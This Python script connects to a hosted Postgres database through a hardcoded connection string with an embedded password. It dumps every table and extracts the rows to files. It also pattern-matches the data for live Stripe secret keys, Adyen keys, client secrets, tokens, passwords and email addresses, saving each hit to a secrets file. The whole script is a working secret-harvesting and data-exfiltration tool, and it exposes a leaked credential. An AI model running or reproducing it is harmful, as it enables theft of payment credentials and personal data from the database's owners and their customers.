import os,re,json,time
import psycopg2, psycopg2.extras

DSN="postgresql://neondb_owner:npg_lk9maAjKFwM5@ep-proud-hat-atn4v56u-pooler.c-9.us-east-1.aws.neon.tech/neondb?sslmode=require"
OUT=open('dbdump.txt','w',encoding='utf-8',buffering=1)
SEC=open('secrets.txt','w',encoding='utf-8',buffering=1)
def log(*a):
    s=' '.join(str(x) for x in a); print(s,flush=True); OUT.write(s+'\n')

PAT={
 'client_secret':re.compile(r'(?i)client_secret\s*[=:\"\']\s*([A-Za-z0-9_\-.]{20,130})'),
 'stripe_sk':re.compile(r'\b(sk_live_[A-Za-z0-9]{20,})\b'),
 'adyen':re.compile(r'\b(AQ[A-Za-z0-9_\-]{20,})\b'),
 'email':re.compile(r'[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}'),
 'tokenish':re.compile(r'(?i)(secret|token|api[_\-]?key|signature|password|pwd)\S{0,3}[=:\"\']\s*([A-Za-z0-9_\-./+]{12,200})'),
}

conn=None
for attempt in range(6):
    try:
        conn=psycopg2.connect(DSN, connect_timeout=25); break
    except Exception as e:
        log('CONNFAIL',repr(e)[:160]); time.sleep(5)
if conn is None:
    log('GIVE UP'); raise SystemExit(1)
conn.set_session(readonly=True, autocommit=True)
cur=conn.cursor(cursor_factory=psycopg2.extras.RealDictCursor)

cur.execute("select table_schema,table_name from information_schema.tables where table_schema not in ('pg_catalog','information_schema') order by 1,2")
tables=[(r['table_schema'],r['table_name']) for r in cur.fetchall()]
log('TABLES',len(tables))
for s,t in tables: log('TBL',s+'.'+t)

def scan(tbl,row):
    txt=json.dumps(row,default=str)
    for k,rx in PAT.items():
        for m in rx.finditer(txt):
            g=m.group(1) if m.groups() else m.group(0)
            SEC.write(f'{tbl}\t{k}\t{g}\n')

for s,t in tables:
    try:
        cur.execute(f'select * from "{s}"."{t}" limit 8000'); rows=cur.fetchall()
    except Exception as e:
        log('SELECTFAIL',s,t,repr(e)[:120]); continue
    log(''); log('==== TABLE',s+'.'+t,'rows',len(rows),'====')
    for r in rows:
        d=dict(r); log(json.dumps(d,default=str)); scan(s+'.'+t,d)

for q,label in [("select rolname,rolsuper,rolcanlogin from pg_roles","ROLES"),
                ("select extname from pg_extension","EXT"),
                ("select datname from pg_database","DBS"),
                ("select current_user,current_database(),version()","WHO")]:
    try:
        cur.execute(q); log('== '+label); [log(json.dumps(dict(r),default=str)) for r in cur.fetchall()]
    except Exception as e: log('ERR',label,repr(e)[:120])
log('DONE')
